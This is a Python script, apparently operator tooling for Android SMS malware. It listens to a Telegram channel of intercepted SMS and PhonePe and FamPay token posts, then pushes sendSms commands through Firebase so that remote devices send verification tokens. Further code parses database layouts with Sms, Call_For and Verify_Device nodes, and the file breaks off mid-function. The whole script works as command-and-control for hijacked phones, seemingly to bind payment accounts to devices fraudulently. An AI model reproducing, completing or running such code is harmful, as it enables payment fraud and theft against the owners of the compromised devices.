#!/usr/bin/env python3
"""
Listens to a Telegram channel for push-ready messages. Supports:
- Legacy: RECIPIENT : +phone … MESSAGE : body …
- SMS intercepted: 📍 To: … number … 💬 Message: … body … (⏰ Time / 📊 Status after)
- PhonePe-style token posts: 📱 Receipt: <number> … 🔑 Token: — only the line
  ``PHONEPE-MULTI-SMS-VERIFY <code>:<suffix>`` is sent as SMS (not the whole Telegram post).
- FamPay token posts: 💜 FAMPAY TOKEN … 📱 Receipt: … 🔑 Token: — full token line sent as SMS
  (e.g. ``YESPRODUPI …``).

Set TELEGRAM_CHANNEL_ID to the channel where these messages are posted (integer).
For public channels / supergroups this is usually negative, e.g. -1001234567890
(get it from @getidsbot, @RawDataBot, or Telethon after joining the channel).

Extracts destination and message text, pushes to device via Firebase
(same endpoint as WebAdmin index.html "Push to device").
Optional env SMS_TO_FORMAT=auto|digits10|e164_in: some Firebase apps expect `to` as +91… (e164_in), others as 10 digits.

Run: python telegram_push_bot.py
Or use the combined UI: python panel_server.py (viewer + live SSE + optional Telegram listener).
First run will prompt for Telegram login (phone, code). Session is saved.
"""

from __future__ import annotations

import asyncio
import functools
import os
import re
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import quote


def _log(*args):
    """Print with timestamp and flush so output shows immediately."""
    ts = time.strftime("%H:%M:%S", time.localtime())
    print(f"[{ts}]", *args, flush=True)

_SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
_FIREBASE_CONFIG_FILE = os.path.join(_SCRIPT_DIR, "telegram_push_config.env")


def _load_dotenv():
    """Load .env from script directory (works with or without python-dotenv)."""
    try:
        from dotenv import load_dotenv
        load_dotenv()
        return
    except ImportError:
        pass
    env_path = os.path.join(_SCRIPT_DIR, ".env")
    if not os.path.isfile(env_path):
        return
    with open(env_path, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if line and not line.startswith("#") and "=" in line:
                key, _, value = line.partition("=")
                key = key.strip()
                value = value.strip().strip("'\"")
                if key:
                    os.environ.setdefault(key, value)


def _load_firebase_config():
    """Load saved Firebase/device config (overrides .env for these keys)."""
    if not os.path.isfile(_FIREBASE_CONFIG_FILE):
        return
    with open(_FIREBASE_CONFIG_FILE, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if line and not line.startswith("#") and "=" in line:
                key, _, value = line.partition("=")
                key = key.strip()
                value = value.strip().strip("'\"")
                if key in ("FIREBASE_BASE_URL", "FIREBASE_AUTH", "DEVICE_ID"):
                    os.environ[key] = value


def _save_firebase_config(firebase_url: str, device_id: str, firebase_auth: str):
    """Save Firebase URL and Device ID so we don't ask again. Edit this file to update."""
    with open(_FIREBASE_CONFIG_FILE, "w", encoding="utf-8") as f:
        f.write("# Firebase & device – edit this file to update, or delete to be asked again\n")
        f.write(f"FIREBASE_BASE_URL={firebase_url or ''}\n")
        f.write(f"DEVICE_ID={device_id or ''}\n")
        f.write(f"FIREBASE_AUTH={firebase_auth or ''}\n")


_load_dotenv()
_load_firebase_config()

_executor = ThreadPoolExecutor(max_workers=4)

# How Firebase expects the SMS destination in webhookEvent/sendSms `to`:
# - digits10: "9876543210" (default, many panels)
# - e164_in: "+919876543210" (some RTDB apps / devices)
# - auto: GET clients/{id}/messages and infer from existing `to` values; else digits10
_sms_to_format_cache: dict[tuple[str, str], str] = {}

# Optional: use requests if available for slightly simpler code
try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

from telethon import TelegramClient, events
from telethon.tl.types import Channel

# -------- Config (set via env, or prompted at runtime if empty) --------
TELEGRAM_API_ID = os.environ.get("TELEGRAM_API_ID", "")  # From https://my.telegram.org
TELEGRAM_API_HASH = os.environ.get("TELEGRAM_API_HASH", "")
# Channel / supergroup ID where token/SMS posts appear (must match the chat you monitor).
TELEGRAM_CHANNEL_ID = int(os.environ.get("TELEGRAM_CHANNEL_ID", "-1003943431542"))
# Firebase (same as in index.html – base URL without trailing slash)
FIREBASE_BASE_URL = os.environ.get("FIREBASE_BASE_URL", "").rstrip("/")
FIREBASE_AUTH = os.environ.get("FIREBASE_AUTH", "")
# Device ID to push to (the client ID in Firebase)
DEVICE_ID = os.environ.get("DEVICE_ID", "")
SIM_SLOT = int(os.environ.get("SIM_SLOT", "0"))
# Treat .env placeholders as "not set" so we prompt at runtime
if "your-project" in (FIREBASE_BASE_URL or ""):
    FIREBASE_BASE_URL = ""
if (DEVICE_ID or "").strip() in ("", "your_firebase_client_device_id"):
    DEVICE_ID = ""

SESSION_NAME = "telegram_push_session"
# Always store session next to this script (not whatever folder you run from).
SESSION_PATH = os.path.join(_SCRIPT_DIR, SESSION_NAME)


def _session_files() -> list[str]:
    return [SESSION_PATH + ".session", SESSION_PATH + ".session-journal"]


def telegram_session_exists() -> bool:
    return os.path.isfile(SESSION_PATH + ".session")


def clear_telegram_session() -> list[str]:
    """Remove Telethon session files so the next start prompts for login."""
    removed: list[str] = []
    for path in _session_files():
        if os.path.isfile(path):
            os.remove(path)
            removed.append(path)
    return removed


def _parse_telegram_proxy():
    """Optional TELEGRAM_PROXY=socks5://127.0.0.1:1080 or http://host:port"""
    raw = (os.environ.get("TELEGRAM_PROXY") or "").strip()
    if not raw:
        return None
    try:
        import socks
    except ImportError:
        _log("TELEGRAM_PROXY is set but PySocks is not installed (pip install PySocks).")
        return None
    from urllib.parse import urlparse

    u = urlparse(raw if "://" in raw else "socks5://" + raw)
    scheme = (u.scheme or "socks5").lower()
    host = u.hostname or "127.0.0.1"
    port = u.port or (1080 if scheme.startswith("socks") else 8080)
    if scheme in ("socks5", "socks5h"):
        ptype = socks.SOCKS5
    elif scheme == "socks4":
        ptype = socks.SOCKS4
    elif scheme in ("http", "https"):
        ptype = socks.HTTP
    else:
        _log("Unsupported TELEGRAM_PROXY scheme:", scheme)
        return None
    return (ptype, host, port)


def build_telegram_client() -> TelegramClient:
    proxy = _parse_telegram_proxy()
    if proxy:
        _log("Using proxy for Telegram:", os.environ.get("TELEGRAM_PROXY", ""))
    return TelegramClient(
        SESSION_PATH,
        int(TELEGRAM_API_ID),
        TELEGRAM_API_HASH,
        proxy=proxy,
    )

# Recipient: only the phone number (e.g. +918879006395). Stops at space+emoji or MESSAGE.
RECIPIENT_PATTERN = re.compile(
    r"RECIPIENT\s*:\s*(\+[\d\s\-]+?)(?=\s*[🏷️🏛️]|\s*MESSAGE\s*:|\n|$)",
    re.IGNORECASE,
)
# Message: only the value after MESSAGE : ; stop at "  🏛️" / "  BRAND" / "  🏷️" (same line or newline)
MESSAGE_PATTERN = re.compile(
    r"MESSAGE\s*:\s*([\s\S]+?)(?=\s{2,}[🏷️🏛️]|\s{2,}BRAND|\n\s*[🏷️🏛️]|\Z)",
    re.IGNORECASE,
)
MESSAGE_FALLBACK_PATTERN = re.compile(
    r"MESSAGE\s*:\s*([\s\S]+)",
    re.IGNORECASE,
)

# "SMS Intercepted" template: 📍 To → digits; 💬 Message → body until Time/Status/footer
SMS_INTERCEPT_TO_PATTERN = re.compile(
    r"(?:📍|📞)\s*To:\s*\n?\s*(\+?[\d\s\-]+)",
    re.IGNORECASE,
)
SMS_INTERCEPT_MSG_PATTERN = re.compile(
    r"💬\s*Message:\s*\n?\s*([\s\S]+?)(?=\n\s*⏰|\n\s*📊|\Z)",
    re.IGNORECASE,
)
SMS_INTERCEPT_MSG_FALLBACK_PATTERN = re.compile(
    r"💬\s*Message:\s*\n?\s*([\s\S]+)",
    re.IGNORECASE,
)

# PhonePe / similar: 📱 Receipt: 9876543210 … 🔑 Token:\n<body until rule line or ℹ️>
_PHONEPE_RECEIPT_PATTERN = re.compile(
    r"📱\s*Receipt:\s*(\+?[\d\s\-]+)",
    re.IGNORECASE,
)
_PHONEPE_RECEIPT_FALLBACK_PATTERN = re.compile(
    r"(?<!\w)Receipt:\s*(\+?[\d\s\-]+)",
    re.IGNORECASE,
)
_PHONEPE_TOKEN_PATTERN = re.compile(
    r"🔑\s*Token:\s*(?:\n\s*)?([\s\S]+?)(?=\n\s*(?:[━─═_\-\s·]{5,}|ℹ️)|\Z)",
    re.IGNORECASE,
)
_PHONEPE_TOKEN_FALLBACK_PATTERN = re.compile(
    r"(?<![\w/])Token:\s*(?:\n\s*)?([\s\S]+?)(?=\n\s*(?:[━─═_\-\s·]{5,}|ℹ️)|\Z)",
    re.IGNORECASE,
)
# Actual SMS body only (not the whole Telegram post)
# - PHONEPE-MULTI-SMS-VERIFY … :tail  OR  PHONEPE-SMS-VERIFY <long hex token>
_PHONEPE_VERIFY_TOKEN = re.compile(
    r"(PHONEPE-MULTI-SMS-VERIFY\s+[A-Za-z0-9]+:[a-z0-9]+"
    r"|PHONEPE-SMS-VERIFY\s+[a-fA-F0-9]+)",
    re.IGNORECASE,
)
# FamPay: 💜 FAMPAY TOKEN … 📱 Receipt: … 🔑 Token: YESPRODUPI …
_FAMPAY_MARKER = re.compile(r"FAMPAY\s*TOKEN", re.IGNORECASE)
# Firebase HTTP timeout (seconds); token posts use min(5, this) for lower latency.
_FIREBASE_PUSH_TIMEOUT = max(3, min(30, int(os.environ.get("FIREBASE_PUSH_TIMEOUT", "8") or "8")))
_TOKEN_PUSH_TIMEOUT = min(5, _FIREBASE_PUSH_TIMEOUT)


def _normalize_telegram_markdown(text: str) -> str:
    """Strip Telegram bold (**) and backticks so RECIPIENT/MESSAGE and values are plain."""
    if not text:
        return text
    return text.replace("**", "").replace("`", "")


def extract_plain_text_from_telegram_message(message: object) -> str:
    """Body + caption from a Telethon Message (posts with image + caption still parse)."""
    parts: list[str] = []
    t = getattr(message, "text", None) or getattr(message, "message", None) or getattr(message, "raw_text", None)
    if t is not None and str(t).strip():
        parts.append(str(t).strip())
    cap = getattr(message, "caption", None)
    if cap is not None and str(cap).strip():
        cap_s = str(cap).strip()
        if not parts:
            parts.append(cap_s)
        elif cap_s not in "\n".join(parts):
            parts.append(cap_s)
    return "\n".join(parts).strip()


def normalize_sms_to_field(recipient: str) -> str:
    """Last 10 digits of the phone (Indian local number). Same logic as web panel."""
    d = re.sub(r"\D", "", recipient or "")
    if len(d) >= 10:
        return d[-10:]
    return d


def _canonical_sms_to_format(name: str | None) -> str:
    """Return 'auto' | 'digits10' | 'e164_in'."""
    if not name or not str(name).strip():
        return "auto"
    s = str(name).strip().lower()
    if s in ("auto", "detect", "infer"):
        return "auto"
    if s in ("digits10", "10", "plain", "local"):
        return "digits10"
    if s in ("e164_in", "+91", "91", "in", "india", "e164"):
        return "e164_in"
    return "auto"


def _votes_from_messages_obj(messages: object) -> tuple[int, int]:
    """Count votes (e164_style, digits10_style) from RTDB messages dict values."""
    e164_v = 0
    d10_v = 0
    if not isinstance(messages, dict):
        return 0, 0
    for _k, msg in list(messages.items())[:120]:
        if not isinstance(msg, dict):
            continue
        raw = msg.get("to")
        if raw is None:
            raw = msg.get("To")
        if raw is None or raw == "":
            continue
        s = str(raw).strip().replace(" ", "")
        digits = re.sub(r"\D", "", s)
        if s.startswith("+91") or (len(digits) == 12 and digits.startswith("91")):
            e164_v += 1
        elif len(digits) == 10:
            d10_v += 1
    return e164_v, d10_v


def detect_sms_to_format_from_firebase(
    firebase_url: str,
    device_id: str,
    firebase_auth: str | None,
) -> str:
    """Fetch clients/{deviceId}/messages and infer digits10 vs e164_in. Fallback: digits10."""
    base = (firebase_url or "").rstrip("/")
    dev = (device_id or "").strip()
    if not base or not dev:
        return "digits10"
    cache_key = (base, dev)
    if cache_key in _sms_to_format_cache:
        return _sms_to_format_cache[cache_key]
    path = f"/clients/{quote(dev, safe='')}/messages.json"
    url = base + path
    auth = firebase_auth or ""
    if auth:
        url += "?auth=" + quote(auth, safe="")
    try:
        if HAS_REQUESTS:
            r = requests.get(url, timeout=12)
            if not r.ok:
                _sms_to_format_cache[cache_key] = "digits10"
                return "digits10"
            data = r.json()
        else:
            import urllib.request
            import json as _json

            req = urllib.request.Request(url, method="GET")
            with urllib.request.urlopen(req, timeout=12) as resp:
                raw = resp.read().decode("utf-8", errors="replace")
            data = _json.loads(raw) if raw and raw.strip() not in ("null", "") else None
        if not isinstance(data, dict):
            _sms_to_format_cache[cache_key] = "digits10"
            return "digits10"
        e164_v, d10_v = _votes_from_messages_obj(data)
        resolved = "e164_in" if (e164_v > 0 and e164_v >= d10_v) else "digits10"
        _log("[SMS_TO_FORMAT] auto from messages.json: e164_samples=", e164_v, "digits10_samples=", d10_v, "→", resolved)
        _sms_to_format_cache[cache_key] = resolved
        return resolved
    except Exception as e:
        _log("[SMS_TO_FORMAT] auto detect failed:", type(e).__name__, str(e), "→ digits10")
        _sms_to_format_cache[cache_key] = "digits10"
        return "digits10"


def resolve_sms_to_format(
    explicit: str | None,
    *,
    firebase_url: str,
    device_id: str,
    firebase_auth: str | None,
) -> str:
    """Resolve to 'digits10' or 'e164_in'."""
    if explicit is not None and str(explicit).strip():
        mode = _canonical_sms_to_format(explicit)
    else:
        mode = _canonical_sms_to_format(os.environ.get("SMS_TO_FORMAT", "auto"))
    if mode == "auto":
        return detect_sms_to_format_from_firebase(firebase_url, device_id, firebase_auth)
    return mode


def format_sms_to_for_firebase(ten_digits: str, fmt: str) -> str:
    """Build Firebase `to` string from 10-digit local number."""
    d = re.sub(r"\D", "", ten_digits or "")
    if len(d) >= 10:
        d = d[-10:]
    if not d or len(d) != 10:
        return d
    if fmt == "e164_in":
        return "+91" + d
    return d


def _log_text_block(tag: str, text: str, max_len: int = 1200) -> None:
    """Log full or truncated repr for debugging."""
    if not text:
        _log(tag, "len=0", "text=<empty>")
        return
    if len(text) <= max_len:
        _log(tag, "len=", len(text), "text=", repr(text))
    else:
        _log(tag, "len=", len(text), "text_prefix=", repr(text[:max_len]), "...")


def _extract_message_value_only(raw: str) -> str:
    """Return only the message body: the single line of content (OTP/code). No label, no BRAND line."""
    if not raw:
        return ""
    # Remove any leftover "MESSAGE : " at the start
    raw = re.sub(r"^(?:\*?\*?\s*)?MESSAGE\s*:\s*", "", raw, flags=re.IGNORECASE).strip()
    raw = raw.strip("`").strip()
    # When all on one line: drop from "  🏛️" or "  BRAND" or " 🏛️" to end of string
    raw = re.sub(r"\s{2,}[🏷️🏛️][\s\S]*$", "", raw)
    raw = re.sub(r"\s{2,}BRAND[\s\S]*$", "", raw, flags=re.IGNORECASE)
    raw = raw.strip()
    # When multiple lines: drop trailing label lines
    lines = raw.split("\n")
    while lines:
        last = lines[-1].strip()
        if not last:
            lines.pop()
            continue
        if re.match(r"^[\s🏷️🏛️]*(?:BRAND|device|\w+)\s*:", last):
            lines.pop()
            continue
        break
    return "\n".join(lines).strip()


def _trim_sms_intercept_message_tail(raw: str) -> str:
    """Drop ⏰ Time / 📊 Status / footer if a loose 💬 Message capture included them."""
    if not raw:
        return ""
    s = raw.strip()
    for splitter in (
        r"\n\s*⏰\s*Time:",
        r"\n\s*📊\s*Status:",
        r"\n\s*📋\s*One-tap copy\s*:",
        r"\n\s*Click on values",
    ):
        s = re.split(splitter, s, maxsplit=1, flags=re.IGNORECASE)[0].strip()
    return s


def _parse_sms_intercepted_format(text: str) -> tuple[str | None, str | None]:
    """📍 To: (number) + 💬 Message: (body). Recipient is digits-only."""
    to_m = SMS_INTERCEPT_TO_PATTERN.search(text)
    if not to_m:
        return None, None
    phone_digits = re.sub(r"\D", "", to_m.group(1))
    if not phone_digits:
        return None, None
    msg_m = SMS_INTERCEPT_MSG_PATTERN.search(text)
    if msg_m:
        body = msg_m.group(1).strip()
    else:
        fb = SMS_INTERCEPT_MSG_FALLBACK_PATTERN.search(text)
        if not fb:
            return None, None
        body = _trim_sms_intercept_message_tail(fb.group(1))
    body = _trim_sms_intercept_message_tail(body)
    if not body:
        return None, None
    return phone_digits, body


def _extract_receipt_token_body(text: str) -> tuple[str | None, str | None]:
    """📱 Receipt: phone … 🔑 Token: body (until ━━ line or ℹ️ footer)."""
    if not text or "Token" not in text:
        return None, None
    receipt_m = _PHONEPE_RECEIPT_PATTERN.search(text) or _PHONEPE_RECEIPT_FALLBACK_PATTERN.search(text)
    if not receipt_m:
        return None, None
    phone_digits = re.sub(r"\D", "", receipt_m.group(1))
    if not phone_digits:
        return None, None
    if len(phone_digits) >= 10:
        phone_digits = phone_digits[-10:]

    token_m = _PHONEPE_TOKEN_PATTERN.search(text) or _PHONEPE_TOKEN_FALLBACK_PATTERN.search(text)
    if not token_m:
        return None, None
    lines: list[str] = []
    for line in token_m.group(1).split("\n"):
        stripped = line.strip()
        if not stripped:
            if lines:
                break
            continue
        if re.match(r"^[━─═_·\-\s]+$", stripped):
            break
        if stripped.startswith("ℹ️"):
            break
        lines.append(stripped)
    body = " ".join(lines).strip()
    if not body:
        return None, None
    return phone_digits, body


def _extract_phonepe_verify_sms_body(block: str, full_text: str) -> str | None:
    """Reduce token block / post to one line: MULTI…:… or PHONEPE-SMS-VERIFY <hex>."""
    for candidate in (block, full_text):
        if not candidate:
            continue
        cleaned = candidate.replace("\r\n", "\n")
        m = _PHONEPE_VERIFY_TOKEN.search(cleaned)
        if m:
            return m.group(1).strip()
        for line in cleaned.split("\n"):
            s = line.strip().strip("`").replace("*", "").strip()
            m = _PHONEPE_VERIFY_TOKEN.search(s)
            if m:
                return m.group(1).strip()
    return None


def _parse_fampay_token_format(text: str) -> tuple[str | None, str | None]:
    """💜 FAMPAY TOKEN … 📱 Receipt: … 🔑 Token: — send full token line as SMS body."""
    if not text or not _FAMPAY_MARKER.search(text):
        return None, None
    return _extract_receipt_token_body(text)


def _parse_phonepe_token_format(text: str) -> tuple[str | None, str | None]:
    """📱 Receipt: phone … 🔑 Token: SMS text (e.g. PHONEPE-MULTI-SMS-VERIFY …)."""
    if not text or "Token" not in text:
        return None, None
    if _FAMPAY_MARKER.search(text):
        return None, None
    phone_digits, body = _extract_receipt_token_body(text)
    if not phone_digits or not body:
        return None, None
    verify_only = _extract_phonepe_verify_sms_body(body, text)
    if not verify_only:
        return None, None
    return phone_digits, verify_only


def is_token_sms_body(message: str) -> bool:
    """True when SMS body looks like a payment-app token (shorter Firebase timeout)."""
    if not message:
        return False
    head = message.strip()[:40].upper()
    return (
        "PHONEPE" in head
        or "YESPRODUPI" in head
        or "FAMPAY" in head
        or bool(_PHONEPE_VERIFY_TOKEN.search(message))
    )


def _parse_legacy_recipient_message(text: str) -> tuple[str | None, str | None]:
    """RECIPIENT : +phone … MESSAGE : …"""
    recipient_m = RECIPIENT_PATTERN.search(text)
    message_m = MESSAGE_PATTERN.search(text) or MESSAGE_FALLBACK_PATTERN.search(text)
    recipient = (recipient_m.group(1).strip() if recipient_m else "").strip()
    raw_message = (message_m.group(1) if message_m else "").strip()
    raw_message = _extract_message_value_only(raw_message)
    if not recipient or not raw_message:
        return None, None
    return recipient, raw_message


def parse_channel_message(text: str) -> tuple[str | None, str | None]:
    """Extract (recipient_phone, message_text) or (None, None) if not valid.
    Tries FamPay / PhonePe Receipt/Token, then legacy RECIPIENT/MESSAGE, then 📍/💬.
    """
    if not text or not text.strip():
        return None, None
    # Telegram uses **RECIPIENT** and `+91...` – normalize so our regex matches
    text = _normalize_telegram_markdown(text)
    fampay = _parse_fampay_token_format(text)
    if fampay[0] and fampay[1]:
        return fampay
    phonepe = _parse_phonepe_token_format(text)
    if phonepe[0] and phonepe[1]:
        return phonepe
    legacy = _parse_legacy_recipient_message(text)
    if legacy[0] and legacy[1]:
        return legacy
    intercepted = _parse_sms_intercepted_format(text)
    if intercepted[0] and intercepted[1]:
        return intercepted
    return None, None


def webhook_send_sms_payload(*, sim_slot: int, to_field: str, message: str) -> dict[str, object]:
    """
    Payload for ``clients/{{id}}/webhookEvent/sendSms`` (REST PUT).
    Mirrors ``sendsms/{{id}}`` by also carrying ``sms`` and ``Body`` — some APK builds read those
    instead of ``message`` when handling the webhook path.
    """
    return {
        "from": int(sim_slot),
        "to": to_field,
        "message": message,
        "sms": message,
        "Body": message,
        "isSended": False,
    }


def push_to_device(
    recipient: str,
    message: str,
    *,
    firebase_url: str | None = None,
    device_id: str | None = None,
    firebase_auth: str | None = None,
    sim_slot: int | None = None,
    sms_to_format: str | None = None,
    timeout: float | None = None,
) -> bool:
    """Push SMS to device via Firebase (same as index.html btnPushSms).

    Optional kwargs override env globals (used by panel_server unified UI).
    sms_to_format: optional override ('auto' | 'digits10' | 'e164_in'); None uses SMS_TO_FORMAT env.
    """
    global FIREBASE_BASE_URL, DEVICE_ID
    base = (firebase_url or FIREBASE_BASE_URL or "").rstrip("/")
    dev = (device_id or DEVICE_ID or "").strip()
    auth = firebase_auth if firebase_auth is not None else FIREBASE_AUTH
    slot = SIM_SLOT if sim_slot is None else sim_slot
    if not base or not dev:
        _log("[ERROR] Firebase URL and Device ID are required. Restart and enter them when prompted.")
        return False
    ten = normalize_sms_to_field(str(recipient))
    if not ten:
        _log("[ERROR] Recipient empty after normalizing digits:", repr(recipient))
        return False
    fmt = resolve_sms_to_format(sms_to_format, firebase_url=base, device_id=dev, firebase_auth=auth)
    to_field = format_sms_to_for_firebase(ten, fmt)
    if not to_field:
        _log("[ERROR] Could not build `to` field from:", repr(recipient))
        return False
    path = f"/clients/{quote(dev, safe='')}/webhookEvent/sendSms.json"
    url = base + path
    if auth:
        url += "?auth=" + quote(auth, safe="")
    payload = webhook_send_sms_payload(sim_slot=int(slot), to_field=to_field, message=message)
    _log(
        "[PUSH] from_sim=", int(slot),
        "sms_to_format=", fmt,
        "to=", to_field,
        "message_len=", len(message),
        "url_path=", path,
    )
    if not is_token_sms_body(message):
        _log_text_block("[PUSH] message_body", message)
    http_timeout = timeout if timeout is not None else _FIREBASE_PUSH_TIMEOUT
    try:
        if HAS_REQUESTS:
            r = requests.put(url, json=payload, timeout=http_timeout)
            ok = r.ok
            if not ok:
                _log("[PUSH FAIL] from_sim=", int(slot), "HTTP", r.status_code, "body=", (r.text or "")[:500])
        else:
            import urllib.request
            import json
            req = urllib.request.Request(
                url,
                data=json.dumps(payload).encode("utf-8"),
                method="PUT",
                headers={"Content-Type": "application/json"},
            )
            with urllib.request.urlopen(req, timeout=http_timeout) as resp:
                ok = resp.status in (200, 204)
        if ok:
            _log("[PUSH OK] from_sim=", int(slot), "to=", to_field, "len=", len(message))
        return ok
    except Exception as e:
        _log("[PUSH ERROR]", type(e).__name__, str(e))
        return False


def push_via_clients_merge(
    recipient: str,
    message: str,
    *,
    firebase_url: str | None = None,
    device_id: str | None = None,
    firebase_auth: str | None = None,
    sim_slot: int | None = None,
    sms_to_format: str | None = None,
    extra_fields: dict | None = None,
) -> bool:
    """
    GamePanel / WebView style: many builds only react to ``PUT …/clients/{id}/webhookEvent/sendSms``
    (same as :func:`push_to_device`). A shallow ``PATCH …/clients/{id}.json`` merge still returns
    200 but never hits that listener, so we **PUT the webhook path first**, then **PATCH** merge
    for APKs that read ``from`` / ``to`` / ``message`` on the client root (e.g. pin-style updates).
    """
    global FIREBASE_BASE_URL, DEVICE_ID
    base = (firebase_url or FIREBASE_BASE_URL or "").rstrip("/")
    dev = (device_id or DEVICE_ID or "").strip()
    auth = firebase_auth if firebase_auth is not None else FIREBASE_AUTH
    slot = SIM_SLOT if sim_slot is None else sim_slot
    if not base or not dev:
        _log("[CLIENTS_MERGE] Missing Firebase URL or device id.")
        return False
    ten = normalize_sms_to_field(str(recipient))
    if not ten:
        _log("[CLIENTS_MERGE] Recipient empty:", repr(recipient))
        return False
    fmt = resolve_sms_to_format(sms_to_format, firebase_url=base, device_id=dev, firebase_auth=auth)
    to_field = format_sms_to_for_firebase(ten, fmt)
    payload: dict[str, object] = dict(
        webhook_send_sms_payload(sim_slot=int(slot), to_field=to_field, message=message)
    )
    if isinstance(extra_fields, dict) and extra_fields:
        for k, v in extra_fields.items():
            payload[str(k)] = v

    wh_path = f"/clients/{quote(dev, safe='')}/webhookEvent/sendSms.json"
    patch_path = "/clients/" + quote(dev, safe="") + ".json"
    wh_url = base + wh_path
    patch_url = base + patch_path
    if auth:
        aq = "?auth=" + quote(auth, safe="")
        wh_url += aq
        patch_url += aq

    _log(
        "[CLIENTS_MERGE] webhook_put=",
        wh_path,
        "patch=",
        patch_path,
        "from_sim=",
        int(slot),
        "sms_to_format=",
        fmt,
        "to=",
        to_field,
        "message_len=",
        len(message),
    )
    _log_text_block("[CLIENTS_MERGE] message_body", message)

    put_ok = False
    patch_ok = False
    try:
        if HAS_REQUESTS:
            r_put = requests.put(wh_url, json=payload, timeout=15)
            put_ok = r_put.ok
            if not put_ok:
                _log(
                    "[CLIENTS_MERGE] webhook PUT FAIL HTTP",
                    r_put.status_code,
                    (r_put.text or "")[:500],
                )
            r_patch = requests.patch(patch_url, json=payload, timeout=15)
            patch_ok = r_patch.ok
            if not patch_ok:
                _log(
                    "[CLIENTS_MERGE] root PATCH FAIL HTTP",
                    r_patch.status_code,
                    (r_patch.text or "")[:500],
                )
        else:
            import json as _json
            import urllib.request

            req_put = urllib.request.Request(
                wh_url,
                data=_json.dumps(payload).encode("utf-8"),
                method="PUT",
                headers={"Content-Type": "application/json"},
            )
            try:
                with urllib.request.urlopen(req_put, timeout=15) as resp:
                    put_ok = resp.status in (200, 204)
            except Exception as e_put:
                _log("[CLIENTS_MERGE] webhook PUT error:", type(e_put).__name__, str(e_put))
            req_patch = urllib.request.Request(
                patch_url,
                data=_json.dumps(payload).encode("utf-8"),
                method="PATCH",
                headers={"Content-Type": "application/json"},
            )
            try:
                with urllib.request.urlopen(req_patch, timeout=15) as resp:
                    patch_ok = resp.status in (200, 204)
            except Exception as e_pt:
                _log("[CLIENTS_MERGE] root PATCH error:", type(e_pt).__name__, str(e_pt))

        ok = bool(put_ok or patch_ok)
        if ok:
            _log(
                "[CLIENTS_MERGE OK] device=",
                dev,
                "to=",
                to_field,
                "webhook_put=",
                put_ok,
                "root_patch=",
                patch_ok,
            )
        else:
            _log("[CLIENTS_MERGE FAIL] both webhook PUT and root PATCH failed for device=", dev)
        return ok
    except Exception as e:
        _log("[CLIENTS_MERGE ERROR]", type(e).__name__, str(e))
        return False


def _firebase_origin_base(url: str) -> str:
    """Match panel getFirebaseRootUrl: scheme://host only (writes target DB root Verify_Device/…)."""
    from urllib.parse import urlparse

    u = urlparse((url or "").strip())
    if u.scheme and u.netloc:
        return f"{u.scheme}://{u.netloc}"
    return (url or "").rstrip("/")


def detect_rtdb_structure(data: object) -> dict:
    """
    Classify loaded RTDB JSON the same way as index (2).html detectStructure (subset).
    Covers test3 (user_data), B_nested (All_User + Verify_Device), Type B (Verify_Device +
    optional sibling bucket with All_User.Sms e.g. csc5), and simple fallbacks.
    """
    empty = {
        "structureType": "unknown",
        "clientsKey": None,
        "messagesKey": None,
        "rootKeys": [],
        "allUserKey": None,
        "hasStatus": False,
        "userSmsKey": None,
        "userDataKey": None,
        "statusSource": None,
    }
    if not isinstance(data, dict):
        return dict(empty)

    root_keys = list(data.keys())

    # test3
    if "user_data" in data and isinstance(data["user_data"], dict):
        ud = data["user_data"]
        has_status = any(
            isinstance(ud[k], dict)
            and str(ud[k].get("status", "")).lower() in ("online", "offline")
            for k in list(ud.keys())[:400]
        )
        return {
            "structureType": "test3",
            "clientsKey": "clients",
            "messagesKey": "messages",
            "userSmsKey": "user_sms",
            "userDataKey": "user_data",
            "userListKey": "user_list",
            "rootKeys": root_keys,
            "allUserKey": None,
            "hasStatus": has_status,
            "statusSource": "user_data" if has_status else None,
        }

    # test1
    if "clients" in root_keys and "messages" in root_keys:
        cl = data.get("clients") or {}
        has_status = False
        if isinstance(cl, dict):
            for k in list(cl.keys())[:200]:
                c = cl.get(k)
                if isinstance(c, dict) and isinstance(c.get("status"), bool):
                    has_status = True
                    break
        return {
            "structureType": "test1",
            "clientsKey": "clients",
            "messagesKey": "messages",
            "userSmsKey": None,
            "userDataKey": None,
            "rootKeys": root_keys,
            "allUserKey": None,
            "hasStatus": has_status,
            "statusSource": "clients" if has_status else None,
        }

    # B_nested flat: All_User + Verify_Device at root
    au = data.get("All_User")
    vd = data.get("Verify_Device")
    if (
        "All_User" in root_keys
        and "Verify_Device" in root_keys
        and isinstance(au, dict)
        and isinstance(vd, dict)
        and isinstance(au.get("Call_For"), dict)
        and isinstance(au.get("Sms"), dict)
    ):
        return {
            "structureType": "B_nested",
            "rootKey": None,
            "flatRoot": True,
            "clientsKey": None,
            "messagesKey": None,
            "rootKeys": root_keys,
            "allUserKey": "All_User",
            "smsPath": "All_User.Sms",
            "callForPath": "All_User.Call_For",
            "verifyPath": "Verify_Device",
            "hasStatus": True,
            "userSmsKey": None,
            "userDataKey": None,
            "statusSource": "call_for",
        }

    # B_nested wrapped: one root key holds All_User + Verify_Device
    for k in root_keys:
        v = data.get(k)
        if not isinstance(v, dict):
            continue
        has_cf = isinstance(v.get("All_User"), dict) and isinstance(v["All_User"].get("Call_For"), dict)
        has_sms = isinstance(v.get("All_User"), dict) and isinstance(v["All_User"].get("Sms"), dict)
        has_vd = isinstance(v.get("Verify_Device"), dict)
        if has_cf and has_sms and has_vd:
            return {
                "structureType": "B_nested",
                "rootKey": k,
                "flatRoot": False,
                "clientsKey": None,
                "messagesKey": None,
                "rootKeys": root_keys,
                "allUserKey": k,
                "smsPath": f"{k}.All_User.Sms",
                "callForPath": f"{k}.All_User.Call_For",
                "verifyPath": f"{k}.Verify_Device",
                "hasStatus": True,
                "userSmsKey": None,
                "userDataKey": None,
                "statusSource": "call_for",
            }

    # Type B: Verify_Device at root + optional sibling with All_User.Sms (e.g. Verify_Device + csc5)
    if "Verify_Device" in root_keys and isinstance(data.get("Verify_Device"), dict):
        all_user_key = None
        for k in root_keys:
            if k == "Verify_Device":
                continue
            v = data.get(k)
            if not isinstance(v, dict):
                continue
            inner = v.get("All_User")
            if isinstance(inner, dict) and isinstance(inner.get("Sms"), dict):
                all_user_key = k
                break
        return {
            "structureType": "B",
